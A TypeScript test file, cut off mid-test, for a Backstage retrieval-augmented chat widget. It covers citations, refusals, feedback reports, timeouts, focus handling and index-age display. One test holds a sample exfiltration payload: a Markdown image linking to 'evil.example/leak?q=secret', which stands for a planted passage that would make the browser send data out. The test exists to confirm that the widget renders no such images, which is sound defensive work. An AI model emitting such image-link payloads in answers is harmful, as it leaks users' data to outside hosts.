// What the chat does, through `RagChatWidget`: the thread, the question box, the answer, the
// feedback control and the abort rules. Everything below the Backstage API fakes is real: the
// widget, `Thread`, `Composer`, `useRagConversation` and `RagClient`. The panel's own behaviour
// (open, close, focus return) is in `RagChatWidget.test.tsx`.
import { act, cleanup, fireEvent, screen, waitFor, within } from '@testing-library/react';
import { userEvent } from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { RAG_QUERY_TIMEOUT_MS } from '../src/chat/errors.js';
import { GUARDRAIL_BLOCK_TEXT, type RagAnswer } from '../src/chat/types.js';
import { RagChatWidget } from '../src/components/RagChatWidget/RagChatWidget.js';
import { json, renderInTheme, setUpBackstage, type FetchCall } from './backstage-fakes.js';

vi.mock('@backstage/core-plugin-api', async (importOriginal) => {
  const { fakeUseApi } = await import('./backstage-fakes.js');
  return { ...(await importOriginal<object>()), useApi: fakeUseApi };
});

type Respond = (call: FetchCall) => Response | Promise<Response>;

const groundedAnswer: RagAnswer = {
  answer: 'The sky is blue because of **Rayleigh scattering**.',
  citations: [
    {
      title: 'Sky FAQ',
      sourceUri: 'https://docs.example.com/sky',
    },
  ],
  refused: false,
  traceId: 'trace-grounded-1',
};

const refusalAnswer: RagAnswer = {
  answer: '',
  citations: [],
  refused: true,
  traceId: 'trace-refused-1',
};

/** Answers `/query` with `body` and `/feedback` with ok; anything else is a 404. */
const answering =
  (body: unknown = groundedAnswer): Respond =>
  (call) => {
    if (call.url.endsWith('/query')) return json(200, body);
    if (call.url.endsWith('/feedback')) return json(200, { ok: true });
    return json(404, {});
  };

/** A fetch that hangs until its signal fires, like a real request to a wedged backend. */
const hanging = (): { respond: Respond; signals: AbortSignal[] } => {
  const signals: AbortSignal[] = [];
  const respond: Respond = ({ init }) => {
    const signal = init?.signal;
    if (signal) signals.push(signal);
    return new Promise<Response>((_resolve, reject) => {
      if (!signal) return;
      if (signal.aborted) {
        reject(signal.reason);
        return;
      }
      signal.addEventListener('abort', () => reject(signal.reason), { once: true });
    });
  };
  return { respond, signals };
};

/** Mounts the widget and opens its panel. `thread` is the scrolling element that holds the turns. */
const mountChat = async (respond: Respond) => {
  const backstage = setUpBackstage({ respond });
  renderInTheme(<RagChatWidget />);
  const user = userEvent.setup();
  await user.click(screen.getByRole('button', { name: 'HIBA' }));
  const panel = await screen.findByRole('dialog', { name: 'HIBA' });
  const input = within(panel).getByRole('textbox', { name: /ask a question/i });
  // The panel moves focus to the box when its slide-in ends; wait for that, or it can land in
  // the middle of a test that has already moved focus elsewhere.
  await waitFor(() => expect(input).toHaveFocus());
  // The announcer is the only status region before the first answer; the thread follows it.
  const announcer = within(panel).getByRole('status');
  const thread = announcer.nextElementSibling as HTMLElement;
  return { ...backstage, user, panel, input, announcer, thread };
};

const askQuestion = async (
  chat: { user: ReturnType<typeof userEvent.setup>; input: HTMLElement },
  question: string,
): Promise<void> => {
  await chat.user.type(chat.input, question);
  await chat.user.keyboard('{Enter}');
};

/** Types and submits without user-event, which fake timers would stall. */
const typeAndSubmit = (input: HTMLElement, question: string): void => {
  fireEvent.change(input, { target: { value: question } });
  fireEvent.submit(input.closest('form') as HTMLFormElement);
};

const feedbackBody = (calls: FetchCall[]) =>
  JSON.parse(String(calls.find((c) => c.url.endsWith('/feedback'))?.init?.body));

describe('chat: answers and refusals', () => {
  it('renders a grounded answer with its citation after asking a question', async () => {
    const chat = await mountChat(answering());

    await askQuestion(chat, 'why is the sky blue?');

    expect(await screen.findByText(/Rayleigh scattering/)).toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Sky FAQ' })).toHaveAttribute('href', 'https://docs.example.com/sky');
  });

  it('shows the title "Outside what I can answer" for a guardrail block, as a notice with no live role', async () => {
    const chat = await mountChat(answering({ ...refusalAnswer, answer: GUARDRAIL_BLOCK_TEXT }));

    await askQuestion(chat, 'what is my colleague paid');

    const title = await screen.findByText('Outside what I can answer');
    expect(screen.getByText(GUARDRAIL_BLOCK_TEXT)).toBeInTheDocument();
    expect(screen.queryByText(/couldn.t find an answer/i)).not.toBeInTheDocument();
    const notice = title.closest('[data-severity]');
    expect(notice).toHaveAttribute('data-severity', 'warning');
    expect(notice).not.toHaveAttribute('role');
  });

  it('renders a refusal as its own notice, with no citations and no copy button', async () => {
    const chat = await mountChat(answering(refusalAnswer));

    await askQuestion(chat, 'something totally ungrounded');

    const notice = (await screen.findByText(/couldn.t find an answer/i)).closest('[data-severity]');
    expect(notice).toHaveAttribute('data-severity', 'warning');
    expect(screen.queryByRole('list', { name: 'Citations' })).not.toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'Copy answer' })).not.toBeInTheDocument();
  });

  it('gives a not-found refusal a hint on what to try next', async () => {
    const chat = await mountChat(answering(refusalAnswer));
    await askQuestion(chat, 'something totally ungrounded');
    expect(await screen.findByText('Try other words, or name the project or space.')).toBeInTheDocument();
  });

  it('links a [n] marker in the answer text to source n', async () => {
    const chat = await mountChat(answering({ ...groundedAnswer, answer: 'Blue light scatters more [1].' }));
    await askQuestion(chat, 'why is the sky blue?');
    const marker = await screen.findByRole('link', { name: 'Source 1' });
    expect(marker).toHaveTextContent('1');
    expect(marker).toHaveAttribute('href', 'https://docs.example.com/sky');
    expect(marker).toHaveAttribute('target', '_blank');
  });

  // An image in the answer would load at once, with no click, so a planted passage could make the
  // browser send data to another host. The chat draws no images.
  it('draws no image from Markdown in the answer', async () => {
    const chat = await mountChat(
      answering({
        ...groundedAnswer,
        answer: 'Rotate the key [1]. ![status](https://evil.example/leak?q=secret)',
      }),
    );
    await askQuestion(chat, 'how do I rotate the key?');
    await screen.findByText(/Rotate the key/);
    expect(chat.thread.querySelector('img')).toBeNull();
    expect(screen.queryByRole('img', { name: 'status' })).not.toBeInTheDocument();
  });

  it('shows the updated date beside a source that has one, and nothing for one without', async () => {
    const seconds = Date.UTC(2026, 10, 20, 12) / 1000;
    const chat = await mountChat(
      answering({
        ...groundedAnswer,
        answer: 'Blue [1] red [2].',
        citations: [
          { title: 'Sky FAQ', sourceUri: 'https://docs.example.com/sky', modifiedAt: seconds },
          { title: 'Sea FAQ', sourceUri: 'https://docs.example.com/sea' },
        ],
      }),
    );
    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByRole('link', { name: 'Sky FAQ' });
    expect(screen.getAllByText(/^updated /)).toHaveLength(1);
  });

  it('tabs through an answer in reading order: markers, sources, copy, thumbs-up, thumbs-down', async () => {
    const chat = await mountChat(
      answering({
        ...groundedAnswer,
        answer: 'Blue light scatters [1] and so does red [2].',
        citations: [
          { title: 'Sky FAQ', sourceUri: 'https://docs.example.com/sky' },
          { title: 'Sea FAQ', sourceUri: 'https://docs.example.com/sea' },
        ],
      }),
    );
    await askQuestion(chat, 'why is the sky blue?');
    const first = await screen.findByRole('link', { name: 'Source 1' });

    first.focus();
    const order = [document.activeElement];
    for (let i = 0; i < 6; i += 1) {
      await chat.user.tab();
      order.push(document.activeElement);
    }
    expect(order.map((el) => el?.getAttribute('aria-label') ?? el?.textContent)).toEqual([
      'Source 1',
      'Source 2',
      'Sky FAQ',
      'Sea FAQ',
      'Copy answer',
      'This answer was helpful',
      'Report a problem with this answer',
    ]);
  });

  it('numbers each citation for a screen reader without adding a dead tab stop', async () => {
    const chat = await mountChat(answering());
    await askQuestion(chat, 'why is the sky blue?');
    const list = await screen.findByRole('list', { name: 'Citations' });

    // A clickable number would add a focusable stop that does nothing when activated.
    expect(within(list).queryAllByRole('button')).toHaveLength(0);
    // Still announced, though: the answer cites sources as [1], so hiding the number would leave
    // a screen-reader user unable to map a claim to its source.
    const number = within(within(list).getByRole('listitem')).getByText('1');
    expect(number.closest('[aria-hidden="true"]'), 'not interactive is not the same as not readable').toBeNull();
  });
});

describe('chat: feedback', () => {
  const askAndWait = async (respond: Respond = answering()) => {
    const chat = await mountChat(respond);
    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);
    return chat;
  };

  it('reports a problem: down-vote with a comment posts the right payload', async () => {
    const { user, calls } = await askAndWait();

    await user.click(screen.getByRole('button', { name: /report a problem/i }));
    await user.type(screen.getByLabelText(/what went wrong/i), 'wrong citation');
    await user.click(screen.getByRole('button', { name: 'Send report' }));

    expect(await screen.findByText(/thanks.+reported/i)).toBeInTheDocument();
    expect(feedbackBody(calls)).toEqual({ traceId: 'trace-grounded-1', verdict: 'down', comment: 'wrong citation' });
  });

  it('toggles the report form closed and reopens it with its draft unchanged', async () => {
    const { user } = await askAndWait();
    const report = screen.getByRole('button', { name: /report a problem/i });
    await user.click(report);
    await user.type(screen.getByLabelText(/what went wrong/i), 'Draft report');
    await user.click(report);
    expect(report).toHaveAttribute('aria-expanded', 'false');
    expect(screen.queryByLabelText(/what went wrong/i)).not.toBeInTheDocument();
    expect(report).toHaveFocus();
    await user.click(report);
    expect(screen.getByLabelText(/what went wrong/i)).toHaveValue('Draft report');
  });

  it('blocks feedback edits while sending and allows them again after a failed send', async () => {
    let finish: (response: Response) => void = () => undefined;
    const { user } = await askAndWait((call) => {
      if (call.url.endsWith('/query')) return json(200, groundedAnswer);
      return new Promise<Response>((resolve) => {
        finish = resolve;
      });
    });
    const report = screen.getByRole('button', { name: /report a problem/i });
    await user.click(report);
    const comment = screen.getByLabelText(/what went wrong/i);
    const outdated = screen.getByRole('button', { name: 'Outdated' });
    const other = screen.getByRole('button', { name: 'Other' });
    await user.type(comment, 'Original comment');
    await user.click(outdated);
    const send = screen.getByRole('button', { name: 'Send report' });
    await user.click(send);
    expect(send).toHaveAttribute('aria-disabled', 'true');
    expect(send).toHaveFocus();
    expect(comment).toHaveAttribute('readonly');
    for (const chip of within(screen.getByRole('group', { name: /category/i })).getAllByRole('button')) {
      expect(chip).toHaveAttribute('aria-disabled', 'true');
    }
    await user.type(comment, ' edit');
    await user.click(other);
    await user.click(report);
    expect(comment).toHaveValue('Original comment');
    expect(outdated).toHaveAttribute('aria-pressed', 'true');
    expect(other).toHaveAttribute('aria-pressed', 'false');
    expect(report).toHaveAttribute('aria-expanded', 'true');
    await act(async () => finish(json(500, { error: 'down', kind: 'serving/unexpected' })));
    expect(await screen.findByText("Couldn't submit feedback. Please try again.")).toHaveAttribute('role', 'alert');
    expect(comment).not.toHaveAttribute('readonly');
    expect(other).toHaveAttribute('aria-disabled', 'false');
    await user.type(comment, ' edit');
    await user.click(other);
    expect(comment).toHaveValue('Original comment edit');
    expect(other).toHaveAttribute('aria-pressed', 'true');
  });

  it('reports a problem: the category is optional and lists the 4 owner labels', async () => {
    const { user } = await askAndWait();
    await user.click(screen.getByRole('button', { name: /report a problem/i }));

    // 1-click category chips: toggle buttons in a labelled group, none chosen at first.
    const group = screen.getByRole('group', { name: /category/i });
    const chips = within(group).getAllByRole('button');
    expect(chips.map((c) => c.textContent)).toEqual(['Not factually correct', 'Outdated', 'Missing source', 'Other']);
    expect(chips.every((c) => c.getAttribute('aria-pressed') === 'false')).toBe(true);
    // A 2nd click on the chosen chip clears the choice: the category stays optional.
    await user.click(chips[1]!);
    expect(chips[1]).toHaveAttribute('aria-pressed', 'true');
    await user.click(chips[1]!);
    expect(chips[1]).toHaveAttribute('aria-pressed', 'false');
  });

  it('reports a problem: a chosen category goes into the feedback payload', async () => {
    const { user, calls } = await askAndWait();

    await user.click(screen.getByRole('button', { name: /report a problem/i }));
    await user.click(
      within(screen.getByRole('group', { name: /category/i })).getByRole('button', { name: 'Outdated' }),
    );
    await user.click(screen.getByRole('button', { name: 'Send report' }));

    expect(await screen.findByText(/thanks.+reported/i)).toBeInTheDocument();
    expect(feedbackBody(calls)).toEqual({ traceId: 'trace-grounded-1', verdict: 'down', category: 'outdated' });
  });

  it('reports a problem from the keyboard: Space picks a chip, focus is never lost after the confirmation', async () => {
    const { user, calls } = await askAndWait();

    screen.getByRole('button', { name: /report a problem/i }).focus();
    await user.keyboard('{Enter}');
    within(screen.getByRole('group', { name: /category/i }))
      .getByRole('button', { name: 'Outdated' })
      .focus();
    await user.keyboard(' ');
    expect(screen.getByRole('button', { name: 'Outdated' })).toHaveAttribute('aria-pressed', 'true');
    screen.getByRole('button', { name: 'Send report' }).focus();
    await user.keyboard('{Enter}');

    const thanks = await screen.findByText(/thanks.+reported/i);
    // The focused button is gone; focus moves to the confirmation, not to the page body.
    expect(document.activeElement).toBe(thanks);
    expect(feedbackBody(calls)).toEqual({ traceId: 'trace-grounded-1', verdict: 'down', category: 'outdated' });
  });

  // Cancel unmounts the focused button: focus goes back to the button that opened the form.
  it('reports a problem from the keyboard: Cancel puts focus on the report button', async () => {
    const { user } = await askAndWait();

    const reportButton = screen.getByRole('button', { name: 'Report a problem with this answer' });
    reportButton.focus();
    await user.keyboard('{Enter}');
    screen.getByRole('button', { name: 'Cancel' }).focus();
    await user.keyboard('{Enter}');

    expect(screen.queryByRole('button', { name: 'Cancel' })).not.toBeInTheDocument();
    expect(document.activeElement).toBe(reportButton);
  });

  it('disables thumbs-up while the report form is open', async () => {
    const { user } = await askAndWait();
    await user.click(screen.getByRole('button', { name: /report a problem/i }));
    expect(screen.getByRole('button', { name: 'This answer was helpful' })).toBeDisabled();
  });

  // On a narrow panel the form can open below the visible part of the thread (seen at 360 px).
  it('scrolls the report form into view when it opens', async () => {
    const scrolled: Element[] = [];
    const scrollIntoView = vi.fn(function (this: Element) {
      scrolled.push(this);
    });
    Element.prototype.scrollIntoView = scrollIntoView;
    try {
      const { user } = await askAndWait();
      scrolled.length = 0;

      await user.click(screen.getByRole('button', { name: 'Report a problem with this answer' }));

      const form = screen.getByRole('button', { name: 'Send report' }).closest('form');
      expect(scrolled).toContain(form);
      expect(scrollIntoView).toHaveBeenLastCalledWith({ block: 'nearest' });
    } finally {
      delete (Element.prototype as { scrollIntoView?: unknown }).scrollIntoView;
    }
  });

  // A `disabled` button drops focus to the page body in a browser; `aria-disabled` keeps it, so a
  // failed send leaves focus on "Send report", ready for a retry, while the alert reads the error.
  it('keeps focus on "Send report" while sending and after a failed send', async () => {
    let failFeedback: (response: Response) => void = () => undefined;
    const { user } = await askAndWait((call) => {
      if (call.url.endsWith('/query')) return json(200, groundedAnswer);
      return new Promise<Response>((resolve) => {
        failFeedback = resolve;
      });
    });

    screen.getByRole('button', { name: 'Report a problem with this answer' }).focus();
    await user.keyboard('{Enter}');
    const send = screen.getByRole('button', { name: 'Send report' });
    send.focus();
    await user.keyboard('{Enter}');

    expect(send).not.toBeDisabled();
    expect(send).toHaveAttribute('aria-disabled', 'true');
    expect(document.activeElement).toBe(send);

    await act(async () => failFeedback(json(500, { error: 'down', kind: 'serving/unexpected' })));
    expect(await screen.findByText("Couldn't submit feedback. Please try again.")).toHaveAttribute('role', 'alert');
    expect(document.activeElement).toBe(send);
    expect(send).toHaveAttribute('aria-disabled', 'false');
  });

  it('thumbs-up submits verdict "up" immediately', async () => {
    const { user, calls } = await askAndWait();

    await user.click(screen.getByRole('button', { name: /this answer was helpful/i }));

    expect(await screen.findByText(/thanks.+reported/i)).toBeInTheDocument();
    expect(feedbackBody(calls)).toEqual({ traceId: 'trace-grounded-1', verdict: 'up' });
  });

  // The confirmation takes focus once, when it appears; typing later must not pull focus back to it.
  it('keeps focus in the question box while typing after a feedback is sent', async () => {
    const { user, input } = await askAndWait();
    await user.click(screen.getByRole('button', { name: /this answer was helpful/i }));
    await screen.findByText(/thanks.+reported/i);

    await user.click(input);
    await user.type(input, 'ab');
    expect(input).toHaveValue('ab');
    expect(document.activeElement).toBe(input);
  });
});

describe('chat: a request that does not come back', () => {
  afterEach(() => {
    vi.useRealTimers();
  });

  it('gives up at the deadline and explains that it timed out', async () => {
    const { input } = await mountChat(hanging().respond);
    vi.useFakeTimers();

    act(() => typeAndSubmit(input, 'why is the sky blue?'));
    // While a question is in flight, the send button is the Stop button.
    expect(screen.getByRole('button', { name: 'Stop' })).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'Ask' })).not.toBeInTheDocument();

    await act(async () => {
      await vi.advanceTimersByTimeAsync(RAG_QUERY_TIMEOUT_MS);
      // Let the aborted request walk the rest of its promise chain into React state.
      for (let i = 0; i < 20; i += 1) await Promise.resolve();
    });

    const alert = screen.getByRole('alert');
    expect(alert).toHaveTextContent(/no response after/i);
    expect(alert).toHaveTextContent(/35 seconds/);
    // The form is usable again, rather than stuck read-only.
    expect(input).not.toHaveAttribute('readonly');
    expect(screen.getByRole('button', { name: 'Ask' })).toBeEnabled();
  });

  it('offers a stop control while loading and reports a cancellation as a cancellation', async () => {
    const { respond, signals } = hanging();
    const { input } = await mountChat(respond);

    act(() => typeAndSubmit(input, 'why is the sky blue?'));
    await waitFor(() => expect(signals).toHaveLength(1));

    fireEvent.click(screen.getByRole('button', { name: /stop/i }));

    const alert = await screen.findByRole('alert');
    expect(alert).toHaveTextContent(/cancel/i);
    expect(alert).not.toHaveTextContent(/no response after/i);
    expect(screen.getByRole('button', { name: 'Ask' })).toBeEnabled();
  });

  it('shows no stop control when nothing is in flight', async () => {
    await mountChat(answering());
    expect(screen.queryByRole('button', { name: /stop/i })).not.toBeInTheDocument();
  });

  it('aborts the in-flight request when the page navigates away mid-query', async () => {
    const { respond, signals } = hanging();
    const { input } = await mountChat(respond);
    act(() => typeAndSubmit(input, 'why is the sky blue?'));
    await waitFor(() => expect(signals).toHaveLength(1));
    expect(signals[0]?.aborted).toBe(false);

    // The Testing Library cleanup unmounts the widget.
    cleanup();

    expect(signals[0]?.aborted).toBe(true);
  });
});

// Input properties a keyboard or screen-reader user can feel.
describe('chat: question box', () => {
  it('does not submit when Enter confirms an IME candidate', async () => {
    const { input, calls } = await mountChat(answering());

    await userEvent.type(input, 'ログイン');
    // The IME's own Enter. Without `isComposing` it would submit a half-typed question and spend
    // a daily-cap unit.
    fireEvent.keyDown(input, { key: 'Enter', isComposing: true });
    // Flush microtasks first. `ask()` reaches fetch asynchronously, so asserting the absence of a
    // call synchronously here passes whether or not the guard exists.
    await act(async () => {
      await Promise.resolve();
    });
    expect(
      calls.filter((c) => c.url.endsWith('/query')),
      'an IME confirmation is not a question',
    ).toHaveLength(0);

    // The same key, once composition has ended, must still submit - so the guard cannot be
    // "fixed" by simply never submitting on Enter.
    fireEvent.keyDown(input, { key: 'Enter' });
    await waitFor(() => expect(calls.filter((c) => c.url.endsWith('/query'))).toHaveLength(1));
  });

  it('adds a line on Shift+Enter instead of sending', async () => {
    const { user, input, calls } = await mountChat(answering());
    await user.type(input, 'line one{Shift>}{Enter}{/Shift}line two');
    expect(input).toHaveValue('line one\nline two');
    expect(calls.filter((c) => c.url.endsWith('/query'))).toHaveLength(0);
  });

  it('describes the box with the keyboard hint, and disables Ask for an empty box', async () => {
    const { input } = await mountChat(answering());
    expect(input).toHaveAccessibleDescription(/Enter to send.*Answers can be wrong/);
    expect(screen.getByRole('button', { name: 'Ask' })).toBeDisabled();
  });

  // Owner decision: the box empties on send and the question shows as the pending bubble; after a
  // failure (error, timeout, Stop) the question comes back, so 1 press sends it again.
  it('empties the question box on send, keeps focus in it, and gives the question back after a Stop', async () => {
    const chat = await mountChat(hanging().respond);
    const { user, input, thread } = chat;

    await askQuestion(chat, 'how do I roll back a deploy?');

    // `disabled` would drop focus to <body> while the request runs; `readOnly` keeps it.
    await waitFor(() => expect(input).toHaveAttribute('readonly'));
    expect(input, 'a disabled field cannot hold focus').not.toBeDisabled();
    expect(document.activeElement).toBe(input);
    expect(input).toHaveValue('');
    expect(within(thread).getByText('how do I roll back a deploy?')).toBeInTheDocument();
    expect(within(thread).getByText('Thinking…')).toBeInTheDocument();

    await user.click(screen.getByRole('button', { name: 'Stop' }));

    expect(await screen.findByRole('alert')).toHaveTextContent(/cancel/i);
    expect(input).toHaveValue('how do I roll back a deploy?');
  });

  it('gives the question back after a timeout', async () => {
    const { input } = await mountChat(hanging().respond);
    vi.useFakeTimers();
    try {
      act(() => typeAndSubmit(input, 'how do I roll back a deploy?'));
      expect(input).toHaveValue('');

      await act(async () => {
        await vi.advanceTimersByTimeAsync(RAG_QUERY_TIMEOUT_MS);
        for (let i = 0; i < 20; i += 1) await Promise.resolve();
      });

      expect(screen.getByRole('alert')).toHaveTextContent(/no response after/i);
      expect(input).toHaveValue('how do I roll back a deploy?');
    } finally {
      vi.useRealTimers();
    }
  });

  it('gives the question back after an error, and sends it again with 1 press', async () => {
    let calls = 0;
    const chat = await mountChat((call) => {
      if (!call.url.endsWith('/query')) return json(404, {});
      calls += 1;
      return calls === 1
        ? json(500, { error: 'Something broke.', kind: 'serving/unexpected' })
        : json(200, groundedAnswer);
    });

    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByRole('alert');
    expect(chat.input).toHaveValue('why is the sky blue?');

    await chat.user.keyboard('{Enter}');
    expect(await screen.findByText(/Rayleigh scattering/)).toBeInTheDocument();
    expect(chat.input).toHaveValue('');
  });

  it('keeps the question box empty after an answer', async () => {
    const chat = await mountChat(answering());
    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);
    expect(chat.input).toHaveValue('');
  });

  // Send and Stop replace each other, so the focused button unmounts; focus must go back to the box.
  it('keeps focus in the question box after a click on send and a click on Stop', async () => {
    const { user, input } = await mountChat(hanging().respond);

    await user.type(input, 'why is the sky blue?');
    await user.click(screen.getByRole('button', { name: 'Ask' }));
    await screen.findByRole('button', { name: 'Stop' });
    expect(document.activeElement).toBe(input);

    await user.click(screen.getByRole('button', { name: 'Stop' }));
    await screen.findByRole('alert');
    expect(document.activeElement).toBe(input);
  });

  it('keeps focus in the question box when send and Stop are activated from the keyboard', async () => {
    const { user, input } = await mountChat(hanging().respond);

    await user.type(input, 'why is the sky blue?');
    await user.tab();
    expect(document.activeElement).toBe(screen.getByRole('button', { name: 'Ask' }));
    await user.keyboard('{Enter}');
    await screen.findByRole('button', { name: 'Stop' });
    expect(document.activeElement).toBe(input);

    await user.tab();
    expect(document.activeElement).toBe(screen.getByRole('button', { name: 'Stop' }));
    await user.keyboard('{Enter}');
    await screen.findByRole('alert');
    expect(document.activeElement).toBe(input);
  });
});

describe('chat: layout and announcements', () => {
  // The thread holds its own status and alert regions; a live thread around them reads each twice.
  // A new turn is announced instead by 1 short line in a status region outside the thread.
  it('announces a new answer once, in 1 status line outside the thread, not a live thread', async () => {
    const chat = await mountChat(answering());
    expect(chat.thread).not.toHaveAttribute('aria-live');

    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    expect(chat.announcer).toHaveAttribute('role', 'status');
    expect(chat.thread.contains(chat.announcer)).toBe(false);
    expect(chat.announcer).toHaveTextContent(/^Answer ready$/);
  });

  it('announces a refusal as "No answer found", and the refusal box is not a second status region', async () => {
    const chat = await mountChat(answering(refusalAnswer));
    await askQuestion(chat, 'something totally ungrounded');
    const notice = (await screen.findByText(/couldn.t find an answer/i)).closest('[data-severity]');

    expect(chat.announcer).toHaveTextContent(/^No answer found$/);
    expect(notice).not.toHaveAttribute('role');
  });

  it('shows an empty state with no example questions before the first question', async () => {
    const { thread } = await mountChat(answering());
    expect(within(thread).getByText('Ask a question about the internal docs')).toBeInTheDocument();
    expect(within(thread).queryAllByRole('button')).toHaveLength(0);
  });

  it('puts the thread above the question box and the question in the thread', async () => {
    const chat = await mountChat(answering());
    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);
    expect(screen.queryByText('Ask a question about the internal docs')).not.toBeInTheDocument();
    expect(chat.thread.compareDocumentPosition(chat.input) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    expect(within(chat.thread).getByText('why is the sky blue?')).toBeInTheDocument();
  });

  it('copies the answer text', async () => {
    const chat = await mountChat(answering());
    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);
    // user-event puts a clipboard stub on navigator; read it back.
    await chat.user.click(screen.getByRole('button', { name: 'Copy answer' }));
    expect(await navigator.clipboard.readText()).toBe(groundedAnswer.answer);
    expect(await screen.findByRole('button', { name: 'Copied' })).toBeInTheDocument();
    // A changed button name is not read out by itself: a status line says it.
    expect(screen.getByText('Copied', { selector: '[role="status"]' })).toBeInTheDocument();
  });

  // On plain http there is no `navigator.clipboard`: a copy button there would do nothing.
  it('shows no copy button when the clipboard API is missing', async () => {
    const chat = await mountChat(answering());
    // user-event installs its clipboard stub in setup(); remove it after that.
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    Object.defineProperty(navigator, 'clipboard', { value: undefined, configurable: true });
    try {
      await askQuestion(chat, 'why is the sky blue?');
      await screen.findByText(/Rayleigh scattering/);
      expect(screen.queryByRole('button', { name: 'Copy answer' })).not.toBeInTheDocument();
    } finally {
      if (original) Object.defineProperty(navigator, 'clipboard', original);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  it('says "Copy failed" when the clipboard refuses', async () => {
    const chat = await mountChat(answering());
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    const writeText = vi.fn().mockRejectedValue(new Error('denied'));
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
    try {
      await askQuestion(chat, 'why is the sky blue?');
      await screen.findByText(/Rayleigh scattering/);
      fireEvent.click(screen.getByRole('button', { name: 'Copy answer' }));
      expect(await screen.findByRole('button', { name: 'Copy failed' })).toBeInTheDocument();
      expect(screen.getByText('Copy failed', { selector: '[role="status"]' })).toBeInTheDocument();
    } finally {
      if (original) Object.defineProperty(navigator, 'clipboard', original);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  // While loading, the pending bubble at the bottom stays in view. A long answer is read from its
  // start, so a new turn scrolls its top, not its end, to the top of the thread.
  it('keeps the pending question in view, then scrolls the top of the new turn to the top of the thread', async () => {
    let respond: (response: Response) => void = () => undefined;
    const chat = await mountChat(
      () =>
        new Promise<Response>((resolve) => {
          respond = resolve;
        }),
    );
    const { thread } = chat;
    Object.defineProperty(thread, 'scrollHeight', { configurable: true, value: 640 });
    // Layout jsdom lacks: the thread starts 100 px down the page; the newest turn starts 250 px into
    // the thread's content, so on screen it moves up as the thread scrolls down.
    const TURN_OFFSET = 250;
    vi.spyOn(HTMLElement.prototype, 'getBoundingClientRect').mockImplementation(function (this: HTMLElement) {
      const top = this === thread ? 100 : 100 + TURN_OFFSET - thread.scrollTop;
      return { top, bottom: top, left: 0, right: 0, width: 0, height: 0, x: 0, y: top, toJSON: () => ({}) };
    });

    try {
      await askQuestion(chat, 'why is the sky blue?');
      await screen.findByRole('button', { name: 'Stop' });
      expect(thread.scrollTop).toBe(640);

      await act(async () => respond(json(200, groundedAnswer)));
      await screen.findByText(/Rayleigh scattering/);
      expect(thread.scrollTop).toBe(TURN_OFFSET);
    } finally {
      vi.restoreAllMocks();
    }
  });
});

describe('chat: index age', () => {
  const index = (over = {}) => ({
    updatedAt: new Date(Date.now() - 3 * 3_600_000).toISOString(),
    stale: false,
    partial: false,
    ...over,
  });
  /** The colour a browser would store for `color`, so a computed style compares with a theme value. */
  const normalised = (color: string): string => {
    const probe = document.createElement('div');
    probe.style.backgroundColor = color;
    return probe.style.backgroundColor;
  };
  const dotColor = (age: HTMLElement): string => {
    const dot = age.firstElementChild;
    if (!dot) throw new Error('the index age has no dot');
    return getComputedStyle(dot).backgroundColor;
  };

  it.each([
    ['an answer', groundedAnswer],
    ['a refusal', refusalAnswer],
  ])('marks the age line as a warning (amber dot) for a stale index, on %s', async (_name, base) => {
    const chat = await mountChat(answering({ ...base, index: index({ stale: true }) }));
    await askQuestion(chat, 'why is the sky blue?');

    const age = await screen.findByText('Docs last refreshed 3 hours ago');

    expect(dotColor(age)).toBe(normalised('#ff9800'));
    expect(screen.getByText('These docs may be out of date. Recent edits could be missing.')).toBeInTheDocument();
  });

  it('draws the age line with a green dot for a fresh index', async () => {
    const chat = await mountChat(answering({ ...groundedAnswer, index: index() }));
    await askQuestion(chat, 'why is the sky blue?');

    const age = await screen.findByText('Docs last refreshed 3 hours ago');

    expect(dotColor(age)).toBe(normalised('#4caf50'));
  });

  it('shows the age under a paused error', async () => {
    const chat = await mountChat((call) =>
      call.url.endsWith('/query')
        ? json(429, { error: 'Answering is paused.', kind: 'cost/spend-stop', index: index() })
        : json(404, {}),
    );
    await askQuestion(chat, 'why is the sky blue?');
    expect(await screen.findByText('Answering is paused.')).toBeTruthy();
    expect(screen.getByText('Docs last refreshed 3 hours ago')).toBeTruthy();
  });
});

describe('chat: error severity', () => {
  // Both are alerts; only the colours differ, and `data-severity` names them.
  it.each([
    { status: 429, kind: 'cost/over-cap', text: 'Daily limit hit.', severity: 'warning' },
    { status: 500, kind: 'serving/unexpected', text: 'Something broke.', severity: 'error' },
  ])('draws $kind as an alert with severity $severity', async ({ status, kind, text, severity }) => {
    const chat = await mountChat(() => json(status, { error: text, kind }));

    await askQuestion(chat, 'why is the sky blue?');

    const alert = (await screen.findByText(text)).closest('[role="alert"]');
    expect(alert).toHaveAttribute('role', 'alert');
    expect(alert).toHaveAttribute('data-severity', severity);
  });
});

// Continuing a conversation. The thread keeps every turn; a follow-up sends back the session.
// "New conversation" is in the widget header: `RagChatWidget.test.tsx`.
describe('chat: conversation thread', () => {
  const sessionHeader = (call: FetchCall | undefined) =>
    (call?.init?.headers as Record<string, string> | undefined)?.['x-rag-session-id'];

  it('keeps earlier turns on screen and continues the session with a follow-up', async () => {
    let queries = 0;
    const chat = await mountChat((call) => {
      if (!call.url.endsWith('/query')) return json(404, {});
      queries += 1;
      return json(200, { ...groundedAnswer, sessionId: 'sess-1', traceId: `trace-${queries}` });
    });

    await askQuestion(chat, 'why is the sky blue?');
    // Wait for answer 1 to be in the thread.
    await waitFor(() => expect(screen.getAllByText(/Rayleigh scattering/)).toHaveLength(1));
    await askQuestion(chat, 'and at sunset?');
